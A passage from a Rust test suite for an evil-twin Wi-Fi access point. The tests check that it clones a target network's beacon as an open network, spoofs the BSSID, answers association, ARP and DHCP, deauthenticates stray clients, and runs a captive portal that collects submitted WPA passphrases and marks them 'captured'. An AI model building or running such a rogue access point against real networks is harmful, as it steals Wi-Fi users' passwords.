        let ap = PortalAp::new(BSSID, SSID.as_bytes().to_vec(), Channel::new(6), twin, options);
        (ap, iface)
    }

    fn parse(frame: &[u8]) -> Packet {
        WlanFrameParser::parse_80211_frame(frame, 0).expect("parse")
    }

    fn associate(ap: &mut PortalAp, iface: &mut SimIface) {
        let auth = wifit3_protocol::auth_assoc::auth_req(&BSSID, &CLIENT);
        ap.handle_packet(iface, &parse(&auth));
        let assoc = wifit3_protocol::auth_assoc::assoc_req(
            &BSSID,
            &CLIENT,
            SSID.as_bytes(),
            &[],
            6,
            None,
            None,
        );
        ap.handle_packet(iface, &parse(&assoc));
    }

    fn data_frame(client: &[u8; 6], ethertype: u16, payload: &[u8]) -> Vec<u8> {
        let mut frame = data_header(true, &BSSID, client);
        frame.extend_from_slice(LLC_SNAP);
        frame.extend_from_slice(&ethertype.to_be_bytes());
        frame.extend_from_slice(payload);
        frame
    }

    fn reply_payload(frame: &[u8]) -> (u16, Vec<u8>) {
        assert_eq!(&frame[..2], &[0x08, 0x02]);
        assert_eq!(&frame[24..30], LLC_SNAP);
        let ethertype = u16::from_be_bytes([frame[30], frame[31]]);
        (ethertype, frame[32..].to_vec())
    }

    fn arp_request(target_ip: &[u8; 4]) -> Vec<u8> {
        let mut out = vec![0, 1, 0x08, 0, 6, 4, 0, 1];
        out.extend_from_slice(&CLIENT);
        out.extend_from_slice(&CLIENT_IP);
        out.extend_from_slice(&[0u8; 6]);
        out.extend_from_slice(target_ip);
        out
    }

    fn dhcp_msg(msg_type: u8, xid: u32, requested_ip: Option<[u8; 4]>) -> Vec<u8> {
        let mut pkt = vec![0u8; 240];
        pkt[0] = 1;
        pkt[1] = 1;
        pkt[2] = 6;
        pkt[4..8].copy_from_slice(&xid.to_be_bytes());
        pkt[28..34].copy_from_slice(&CLIENT);
        pkt[236..240].copy_from_slice(b"\x63\x82\x53\x63");
        let mut opts = vec![53, 1, msg_type];
        if let Some(ip) = requested_ip {
            opts.extend_from_slice(&[50, 4]);
            opts.extend_from_slice(&ip);
        }
        opts.push(255);
        pkt.extend_from_slice(&opts);
        pkt
    }

    fn dhcp_ip(msg_type: u8, requested_ip: Option<[u8; 4]>) -> Vec<u8> {
        use netstack::{ip::build_ipv4, udp::build_udp};
        let udp = build_udp(
            &[0, 0, 0, 0],
            68,
            &[255, 255, 255, 255],
            67,
            &dhcp_msg(msg_type, 0x11223344, requested_ip),
        );
        build_ipv4(&[0, 0, 0, 0], &[255, 255, 255, 255], 17, &udp, 7)
    }

    // ----- open beacon clone ------------------------------------------------------

    #[test]
    fn open_beacon_clone_strips_rsn_rsnxe_and_wpa_keeps_wmm_and_clears_privacy() {
        let clone = open_beacon_clone(&beacon(), 6, None).expect("clone");
        let capability = u16::from_le_bytes([clone[34], clone[35]]);
        assert_eq!(capability, 0x0401); // privacy cleared, ESS kept
        assert_eq!(&clone[10..16], &BSSID);
        assert_eq!(&clone[16..22], &BSSID);
        let mut tags: BTreeMap<u8, Vec<Vec<u8>>> = BTreeMap::new();
        for (tag_id, body, elem) in iter_information_elements(&clone, 36) {
            tags.entry(tag_id).or_default().push(body.to_vec());
            let _ = elem;
        }
        assert!(!tags.contains_key(&0x30));
        assert!(!tags.contains_key(&0xf4));
        // WMM kept, WPA vendor stripped.
        assert!(tags[&0xdd].iter().any(|b| b.starts_with(&[0x00, 0x50, 0xf2, 0x02])));
        assert!(!tags[&0xdd].iter().any(|b| b.starts_with(&[0x00, 0x50, 0xf2, 0x01])));
        // DS channel rewritten to the decoy.
        assert_eq!(tags[&0x03], vec![vec![6]]);
        // A spoofed BSSID rewrites both addr2 and addr3.
        let other = open_beacon_clone(&beacon(), 6, Some(&BSSID_OTHER)).expect("clone");
        assert_eq!(&other[10..16], &BSSID_OTHER);
        assert_eq!(&other[16..22], &BSSID_OTHER);
    }

    #[test]
    fn open_assoc_resp_builder_bits_and_reassoc_fc() {
        let twin = open_beacon_clone(&beacon(), 6, None).expect("twin");
        let resp = open_assoc_resp(&BSSID, &CLIENT, 6, 1, 0, false, &twin);
        assert_eq!(&resp[..2], &[0x10, 0x00]);
        assert_eq!(&resp[4..10], &CLIENT);
        let cap = u16::from_le_bytes([resp[24], resp[25]]);
        let status = u16::from_le_bytes([resp[26], resp[27]]);
        let aid = u16::from_le_bytes([resp[28], resp[29]]);
        assert_eq!(cap, OPEN_CAPABILITY);
        assert_eq!(status, 0);
        assert_eq!(aid & AID_FIELD_BITS, AID_FIELD_BITS);
        // The twin's WMM element is copied in (after the rates IEs).
        assert!(resp.windows(6).any(|w| w == b"\xdd\x07\x00\x50\xf2\x02"));
        let reassoc = open_assoc_resp(&BSSID, &CLIENT, 6, 1, 0, true, &twin);
        assert_eq!(&reassoc[..2], &[0x30, 0x00]);
    }

    // ----- probe / auth / assoc ----------------------------------------------------

    #[test]
    fn probe_requests_counted_and_answered_with_restamped_probe_response() {
        let (mut ap, mut iface) = portal(1, PortalApOptions::new());
        let probe = wifit3_protocol::probe::probe_req(&BSSID, &CLIENT, SSID, 6);
        ap.handle_packet(&mut iface, &parse(&probe));
        let wildcard = wifit3_protocol::probe::probe_req(&BSSID, &CLIENT, "", 6);
        ap.handle_packet(&mut iface, &parse(&wildcard));
        let foreign = wifit3_protocol::probe::probe_req(&BSSID, &CLIENT, "OtherNet", 6);
        ap.handle_packet(&mut iface, &parse(&foreign));
        let sent = iface.sent();
        assert_eq!(sent.len(), 2);
        let stats = ap.stats();
        assert_eq!((stats.probes_direct, stats.probes_wildcard), (1, 1));
        for frame in &sent {
            assert_eq!(&frame[..2], &[0x50, 0x00]);
            assert_eq!(&frame[4..10], &CLIENT);
            assert_eq!(&frame[16..22], &BSSID);
            let tags: Vec<u8> =
                iter_information_elements(frame, 36).into_iter().map(|(t, _, _)| t).collect();
            assert!(!tags.contains(&5)); // TIM dropped
            let tsf = u64::from_le_bytes([
                frame[24], frame[25], frame[26], frame[27], frame[28], frame[29], frame[30],
                frame[31],
            ]);
            assert!(tsf > 0);
        }
    }

    #[test]
    fn auth_open_answered_and_sae_refused_unsupported() {
        let (mut ap, mut iface) = portal(1, PortalApOptions::new());
        let auth = wifit3_protocol::auth_assoc::auth_req(&BSSID, &CLIENT);
        ap.handle_packet(&mut iface, &parse(&auth));
        let sent = iface.sent();
        assert_eq!(sent.len(), 1);
        assert_eq!(&sent[0][..2], &[0xb0, 0x00]);
        assert_eq!(&sent[0][4..10], &CLIENT);
        assert_eq!(&sent[0][24..30], &[0, 0, 2, 0, 0, 0]); // algorithm 0, seq 2, status 0
        assert_eq!(ap.stats().auth, 1);
        assert_eq!(ap.stats().clients["02:aa:bb:cc:dd:ee"].phase, PortalClientPhase::Authed);

        // SAE auth algorithm 3: status 13, no phase advance.
        let mut sae = mac_header([0xb0, 0x00], &BSSID, &CLIENT2, &BSSID, [0, 0]);
        sae.extend_from_slice(&3u16.to_le_bytes());
        sae.extend_from_slice(&1u16.to_le_bytes());
        sae.extend_from_slice(&0u16.to_le_bytes());
        ap.handle_packet(&mut iface, &parse(&sae));
        let sent = iface.sent();
        assert_eq!(sent.len(), 2);
        assert_eq!(&sent[1][24..30], &[3, 0, 2, 0, 13, 0]);
        assert_eq!(ap.stats().auth, 2);
        assert!(!ap.stats().clients.contains_key("02:aa:bb:cc:dd:02"));
        // A frame addressed to another BSSID is ignored.
        let other =
            wifit3_protocol::auth_assoc::auth_req(&[0x00, 0x11, 0x22, 0x33, 0x44, 0x55], &CLIENT);
        ap.handle_packet(&mut iface, &parse(&other));
        assert_eq!(ap.stats().auth, 2);
        assert_eq!(iface.sent().len(), 2);
    }

    #[test]
    fn assoc_open_ok_sae_refused_and_reassoc_sets_the_reassoc_bit() {
        let (mut ap, mut iface) = portal(1, PortalApOptions::new());
        let auth = wifit3_protocol::auth_assoc::auth_req(&BSSID, &CLIENT);
        ap.handle_packet(&mut iface, &parse(&auth));
        let assoc = wifit3_protocol::auth_assoc::assoc_req(
            &BSSID,
            &CLIENT,
            SSID.as_bytes(),
            &[],
            6,
            None,
            None,
        );
        ap.handle_packet(&mut iface, &parse(&assoc));
        let sent = iface.sent();
        assert_eq!(sent.len(), 2);
        assert_eq!(&sent[1][..2], &[0x10, 0x00]);
        assert_eq!(&sent[1][4..10], &CLIENT);
        let cap = u16::from_le_bytes([sent[1][24], sent[1][25]]);
        let status = u16::from_le_bytes([sent[1][26], sent[1][27]]);
        assert_eq!(cap, OPEN_CAPABILITY);
        assert_eq!(status, 0);
        assert!(sent[1].windows(6).any(|w| w == b"\xdd\x07\x00\x50\xf2\x02"));
        assert_eq!(ap.stats().clients["02:aa:bb:cc:dd:ee"].phase, PortalClientPhase::Assocs);

        // SAE association after open auth: status 53, still not associated.
        let sae_rsn = wifit3_protocol::ie::force_psk_akm(
            &generic_rsn_ie(),
            wifit3_types::dot11::AKM_SAE,
            false,
        )
        .expect("SAE RSN");
        let sae_assoc = wifit3_protocol::auth_assoc::assoc_req(
            &BSSID,
            &CLIENT2,
            SSID.as_bytes(),
            &sae_rsn,
            6,
            None,
            None,
        );
        ap.handle_packet(&mut iface, &parse(&sae_assoc));
        let sent = iface.sent();
        assert_eq!(sent.len(), 3);
        let status = u16::from_le_bytes([sent[2][26], sent[2][27]]);
        assert_eq!(status, STATUS_INVALID_PMKID);
        assert!(!ap.stats().clients.contains_key("02:aa:bb:cc:dd:02"));
        assert_eq!(ap.stats().assoc, 2);
    }

    #[test]
    fn eapol_and_eap_frames_are_ignored_on_the_open_twin() {
        let (mut ap, mut iface) = portal(1, PortalApOptions::new());
        let eapol = data_header(true, &BSSID, &CLIENT);
        let mut eapol_frame = eapol;
        eapol_frame.extend_from_slice(&LLC_SNAP_EAPOL);
        eapol_frame.extend_from_slice(
            &eapol_key(0x008a, 16, 1, &[0u8; 32], &[], &[0u8; 16]).expect("eapol"),
        );
        ap.handle_packet(&mut iface, &parse(&eapol_frame));
        assert!(iface.sent().is_empty());
        assert!(ap.stats().clients.is_empty());
        assert_eq!(ap.stats().auth, 0);
    }

    // ----- portal data path ---------------------------------------------------------

    #[test]
    fn associated_arp_and_dhcp_are_answered_and_track_seq_and_lease() {
        let (mut ap, mut iface) = portal(1, PortalApOptions::new());
        associate(&mut ap, &mut iface);
        let base = iface.sent().len();

        let arp = data_frame(&CLIENT, 0x0806, &arp_request(&TWIN_IP));
        ap.handle_packet(&mut iface, &parse(&arp));
        let sent = iface.sent();
        assert_eq!(sent.len(), base + 1);
        assert_eq!(&sent[base][4..10], &CLIENT);
        assert_eq!(&sent[base][10..16], &BSSID);
        assert_eq!(&sent[base][16..22], &BSSID);
        // seq 1: (1 << 4) little-endian in bytes 22..24.
        assert_eq!(u16::from_le_bytes([sent[base][22], sent[base][23]]), 1 << 4);
        let (ethertype, payload) = reply_payload(&sent[base]);
        assert_eq!(ethertype, 0x0806);
        let arp = netstack::arp::parse_arp(&payload).expect("arp");
        assert_eq!(arp.oper, 2);
        assert_eq!(arp.sender_mac, BSSID);
        assert_eq!(arp.sender_ip, TWIN_IP);
        assert_eq!(ap.stats().clients["02:aa:bb:cc:dd:ee"].ip, None);

        // DHCP DISCOVER offers .2 but does not lease it.
        let discover = data_frame(&CLIENT, 0x0800, &dhcp_ip(1, None));
        ap.handle_packet(&mut iface, &parse(&discover));
        let sent = iface.sent();
        assert_eq!(sent.len(), base + 2);
        assert_eq!(u16::from_le_bytes([sent[base + 1][22], sent[base + 1][23]]), 2 << 4);
        let (_, payload) = reply_payload(&sent[base + 1]);
        let ip = netstack::ip::parse_ipv4(&payload).expect("ip");
        assert_eq!(ip.src, TWIN_IP);
        let udp = netstack::udp::parse_udp(&ip.payload).expect("udp");
        let msg = netstack::dhcp::parse_dhcp(&udp.payload).expect("dhcp");
        assert_eq!(msg.msg_type, Some(2)); // OFFER
        assert_eq!(ap.stats().clients["02:aa:bb:cc:dd:ee"].ip, None);

        // DHCP REQUEST commits the lease; the ip appears in the stats.
        let offered = [10, 42, 42, 2];
        let request = data_frame(&CLIENT, 0x0800, &dhcp_ip(3, Some(offered)));
        ap.handle_packet(&mut iface, &parse(&request));
        let sent = iface.sent();
        assert_eq!(sent.len(), base + 3);
        let (_, payload) = reply_payload(&sent[base + 2]);
        let ip = netstack::ip::parse_ipv4(&payload).expect("ip");
        let udp = netstack::udp::parse_udp(&ip.payload).expect("udp");
        let msg = netstack::dhcp::parse_dhcp(&udp.payload).expect("dhcp");
        assert_eq!(msg.msg_type, Some(5)); // ACK
        assert_eq!(ap.stats().clients["02:aa:bb:cc:dd:ee"].ip, Some("10.42.42.2".to_string()));
    }

    #[test]
    fn dhcp_request_without_offer_or_requested_ip_still_commits() {
        let (mut ap, mut iface) = portal(1, PortalApOptions::new());
        associate(&mut ap, &mut iface);
        let base = iface.sent().len();
        // A REQUEST with neither a pending offer nor a requested address:
        // the baseline's _commit falls through to a fresh allocation, so an
        // ACK (not a NAK) comes back.
        let request = data_frame(&CLIENT, 0x0800, &dhcp_ip(3, None));
        ap.handle_packet(&mut iface, &parse(&request));
        let sent = iface.sent();
        assert_eq!(sent.len(), base + 1);
        let (_, payload) = reply_payload(&sent[base]);
        let ip = netstack::ip::parse_ipv4(&payload).expect("ip");
        let udp = netstack::udp::parse_udp(&ip.payload).expect("udp");
        let msg = netstack::dhcp::parse_dhcp(&udp.payload).expect("dhcp");
        assert_eq!(msg.msg_type, Some(5)); // ACK
        assert_eq!(ap.stats().clients["02:aa:bb:cc:dd:ee"].ip, Some("10.42.42.2".to_string()));
    }

    #[test]
    fn stray_tods_data_is_deauthed_while_fromds_and_bad_llc_are_not() {
        let (mut ap, mut iface) = portal(1, PortalApOptions::new());
        // ToDS data from a non-associated client -> deauth reason 7.
        let stray = data_frame(&CLIENT, 0x0806, &arp_request(&TWIN_IP));
        ap.handle_packet(&mut iface, &parse(&stray));
        let sent = iface.sent();
        assert_eq!(sent.len(), 1);
        assert_eq!(sent[0][0], 0xc0);
        assert_eq!(&sent[0][4..10], &CLIENT);
        assert_eq!(&sent[0][10..16], &BSSID);
        assert_eq!(u16::from_le_bytes([sent[0][24], sent[0][25]]), 7);

        // Our own FromDS frames are ignored.
        let fromds = data_header(false, &BSSID, &CLIENT);
        let mut fromds_frame = fromds;
        fromds_frame.extend_from_slice(LLC_SNAP);
        fromds_frame.extend_from_slice(&[0x08, 0x06]);
        fromds_frame.push(b'x');
        ap.handle_packet(&mut iface, &parse(&fromds_frame));
        // ToDS data from an associated client with a non-SNAP LLC is dropped.
        associate(&mut ap, &mut iface);
        let base = iface.sent().len();
        let mut bad = data_header(true, &BSSID, &CLIENT);
        bad.extend_from_slice(&[0x42; 12]);
        ap.handle_packet(&mut iface, &parse(&bad));
        assert_eq!(iface.sent().len(), base);
    }

    #[test]
    fn stray_tods_data_is_ignored_when_stray_deauth_is_off() {
        let (mut ap, mut iface) =
            portal(1, PortalApOptions { stray_deauth: false, ..PortalApOptions::new() });
        let stray = data_frame(&CLIENT, 0x0806, &arp_request(&TWIN_IP));
        ap.handle_packet(&mut iface, &parse(&stray));
        let discover = data_frame(&CLIENT, 0x0800, &dhcp_ip(1, None));
        ap.handle_packet(&mut iface, &parse(&discover));
        assert!(iface.sent().is_empty());
    }

    #[test]
    fn protected_data_to_the_real_ap_is_ignored() {
        let (mut ap, mut iface) = portal(1, PortalApOptions::new());
        associate(&mut ap, &mut iface);
        let base = iface.sent().len();
        let mut frame = data_frame(&CLIENT, 0x0800, &dhcp_ip(1, None));
        frame[1] |= 0x40; // Protected bit: WPA ciphertext
        ap.handle_packet(&mut iface, &parse(&frame));
        assert_eq!(iface.sent().len(), base);
        assert_eq!(ap.stats().clients["02:aa:bb:cc:dd:ee"].ip, None);
    }

    #[test]
    fn http_post_psk_over_portal_data_path_calls_handler_and_renders_result() {
        let calls: Arc<Mutex<Vec<(String, String)>>> = Arc::new(Mutex::new(Vec::new()));
        let calls_hook = Arc::clone(&calls);
        let on_psk: PskFn = Arc::new(move |mac, psk| {
            calls_hook.lock().unwrap().push((mac_to_str(&mac), psk.to_string()));
            Some(true)
        });
        let (mut ap, mut iface) = portal(
            1,
            PortalApOptions {
                on_psk: Some(on_psk),
                redirect_url: "https://example.com/ok".into(),
                ..PortalApOptions::new()
            },
        );
        associate(&mut ap, &mut iface);
        let base = iface.sent().len();

        // TCP SYN -> SYN-ACK
        use netstack::{ip::build_ipv4, tcp::build_tcp};
        let syn = build_ipv4(
            &CLIENT_IP,
            &TWIN_IP,
            6,
            &build_tcp(&CLIENT_IP, &TWIN_IP, 40000, 80, 1000, 0, 0x02, b""),
            9,
        );
        let syn_frame = data_frame(&CLIENT, 0x0800, &syn);
        ap.handle_packet(&mut iface, &parse(&syn_frame));
        let sent = iface.sent();
        assert_eq!(sent.len(), base + 1);
        let (_, payload) = reply_payload(&sent[base]);
        let ip = netstack::ip::parse_ipv4(&payload).expect("ip");
        let synack = netstack::tcp::parse_tcp(&ip.payload).expect("tcp");
        assert_eq!(synack.flags, 0x12);

        // ACK -> no reply
        let ack = build_ipv4(
            &CLIENT_IP,
            &TWIN_IP,
            6,
            &build_tcp(&CLIENT_IP, &TWIN_IP, 40000, 80, 1001, synack.seq + 1, 0x10, b""),
            10,
        );
        let ack_frame = data_frame(&CLIENT, 0x0800, &ack);
        ap.handle_packet(&mut iface, &parse(&ack_frame));
        assert_eq!(iface.sent().len(), base + 1);

        // POST psk=... -> 302 redirect to the configured URL
        let body = b"psk=hunter22";
        let mut request = b"POST / HTTP/1.1\r\nHost: 10.42.42.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: ".to_vec();
        request.extend_from_slice(body.len().to_string().as_bytes());
        request.extend_from_slice(b"\r\n\r\n");
        request.extend_from_slice(body);
        let seg = build_ipv4(
            &CLIENT_IP,
            &TWIN_IP,
            6,
            &build_tcp(&CLIENT_IP, &TWIN_IP, 40000, 80, 1001, synack.seq + 1, 0x18, &request),
            11,
        );
        let seg_frame = data_frame(&CLIENT, 0x0800, &seg);
        ap.handle_packet(&mut iface, &parse(&seg_frame));
        let sent = iface.sent();
        assert_eq!(sent.len(), base + 2);
        let (_, payload) = reply_payload(&sent[base + 1]);
        let ip = netstack::ip::parse_ipv4(&payload).expect("ip");
        let http = netstack::tcp::parse_tcp(&ip.payload).expect("tcp");
        assert_eq!(
            *calls.lock().unwrap(),
            vec![("02:aa:bb:cc:dd:ee".to_string(), "hunter22".to_string())]
        );
        assert!(http.payload.starts_with(b"HTTP/1.1 302 Found\r\n"));
        let text = String::from_utf8_lossy(&http.payload);
        assert!(text.contains("Location: https://example.com/ok\r\n"));
        let rec = &ap.stats().clients["02:aa:bb:cc:dd:ee"];
        assert_eq!(rec.psk_submissions, 1);
        assert!(rec.captured);
        assert_eq!(ap.stats().psk_submissions, 1);
    }

    // ----- client_psk ----------------------------------------------------------------

    #[test]
    fn client_psk_rejects_invalid_without_booking_and_none_handler_uncounted() {
        let calls: Arc<Mutex<Vec<(String, String)>>> = Arc::new(Mutex::new(Vec::new()));
        let calls_hook = Arc::clone(&calls);
        let on_psk: PskFn = Arc::new(move |mac, psk| {
            calls_hook.lock().unwrap().push((mac_to_str(&mac), psk.to_string()));
            Some(true)
        });
        let (ap, _iface) =
            portal(1, PortalApOptions { on_psk: Some(on_psk), ..PortalApOptions::new() });
        assert_eq!(ap.client_psk(CLIENT, "short"), Some(false)); // < 8 bytes
        assert_eq!(ap.client_psk(CLIENT, "longenough\n"), Some(false)); // control char
        assert_eq!(ap.client_psk(CLIENT, "longenough\0"), Some(false));
        assert!(calls.lock().unwrap().is_empty());
        assert_eq!(ap.stats().psk_submissions, 0);
        assert!(ap.stats().clients.is_empty());

        let plain = portal(1, PortalApOptions::new()).0;
        assert_eq!(plain.client_psk(CLIENT, "hunter22"), None);
        assert_eq!(plain.stats().psk_submissions, 0);
        assert!(plain.stats().clients.is_empty());
    }

    #[test]
    fn client_psk_valid_books_stats_and_propagates_handler_verdict() {
        let verdicts: Arc<Mutex<Vec<Option<bool>>>> =
            Arc::new(Mutex::new(vec![Some(true), Some(false), None]));
        let on_psk: PskFn = {
            let verdicts = Arc::clone(&verdicts);
            Arc::new(move |_mac, _psk| verdicts.lock().unwrap().remove(0))
        };
        let (ap, _iface) =
            portal(1, PortalApOptions { on_psk: Some(on_psk), ..PortalApOptions::new() });
        assert_eq!(ap.client_psk(CLIENT, "hunter22"), Some(true));
        assert_eq!(ap.client_psk(CLIENT, "hunter23"), Some(false));
        assert_eq!(ap.client_psk(CLIENT2, "hunter24"), None);
        let stats = ap.stats();
        assert_eq!(stats.clients["02:aa:bb:cc:dd:ee"].psk_submissions, 2);
        assert!(stats.clients["02:aa:bb:cc:dd:ee"].captured);
        assert_eq!(stats.clients["02:aa:bb:cc:dd:02"].psk_submissions, 1);
        assert_eq!(stats.psk_submissions, 3);
        assert_eq!(stats.captured(), 2);
    }

    // ----- lifecycle -------------------------------------------------------------------

    #[test]
    fn start_switches_channel_registers_rx_and_beacons_then_stop_clears_once() {
        let (mut ap, mut iface) = portal(1, PortalApOptions::new());
        ap.start(&mut iface).expect("start");
        assert_eq!(*iface.channel_calls.lock().unwrap(), vec![6]);
        assert_eq!(iface.current_channel(), 6);
        assert_eq!(iface.subs.lock().unwrap().len(), 1);
        // The first beacon is on the air before start() returns.
        let sent = iface.sent();
        assert_eq!(sent.len(), 1);
        assert_eq!(&sent[0][..24], &ap.twin_beacon[..24]);
        assert_eq!(&sent[0][32..], &ap.twin_beacon[32..]);
        let tsf = u64::from_le_bytes([
            sent[0][24],
            sent[0][25],
            sent[0][26],
            sent[0][27],
            sent[0][28],
            sent[0][29],
            sent[0][30],
            sent[0][31],
        ]);
        let now = SystemTime::now().duration_since(UNIX_EPOCH).expect("time").as_micros() as u64;
        assert!(now.saturating_sub(tsf) < 60_000_000);
        // The periodic loop continues once the period elapses.
        ap.maybe_beacon(&mut iface, Instant::now() + BEACON_PERIOD);
        assert_eq!(iface.sent().len(), 2);

        ap.stop(&mut iface);
        assert!(iface.subs.lock().unwrap().is_empty());
        assert_eq!(*iface.fake_mac_clears.lock().unwrap(), 1);
        let count = iface.sent().len();
        // Stopped: beacon cadence and pump are no-ops (the baseline cancelled
        // its beacon task and unregistered its RX callback on stop).
        ap.maybe_beacon(&mut iface, Instant::now() + BEACON_PERIOD * 2);
        ap.pump(&mut iface, Duration::from_millis(10));
        assert_eq!(iface.sent().len(), count);
        ap.stop(&mut iface); // idempotent
        assert_eq!(*iface.fake_mac_clears.lock().unwrap(), 1);
        assert!(iface.subs.lock().unwrap().is_empty());
    }

    #[test]
    fn rx_queue_feeds_pump() {
        let (mut ap, mut iface) = portal(1, PortalApOptions::new());
        ap.start(&mut iface).expect("start");
        // A probe through the registered callback lands in the queue.
        let probe = wifit3_protocol::probe::probe_req(&BSSID, &CLIENT, SSID, 6);
        let packet = parse(&probe);
        let subs = iface.subs.lock().unwrap().clone();
        subs[0](packet);
        ap.pump(&mut iface, Duration::from_millis(50));
        assert_eq!(iface.sent().len(), 2); // start beacon + probe response
        let stats = ap.stats();
        assert_eq!(stats.probes_direct, 1);
    }

    #[test]
    fn start_on_the_same_channel_skips_tuning_and_no_fake_mac_skips_clear() {
        let iface = SimIface { fake_mac_returns: false, ..SimIface::new(6) };
        let mut iface = iface;
        let twin = open_beacon_clone(&beacon(), 6, None).expect("twin");
        let mut ap = PortalAp::new(
            BSSID,
            SSID.as_bytes().to_vec(),
            Channel::new(6),
            twin,
            PortalApOptions::new(),
        );
        ap.start(&mut iface).expect("start");
        assert!(iface.channel_calls.lock().unwrap().is_empty());
        ap.stop(&mut iface);
        assert_eq!(*iface.fake_mac_clears.lock().unwrap(), 0); // active monitor never armed
    }
}
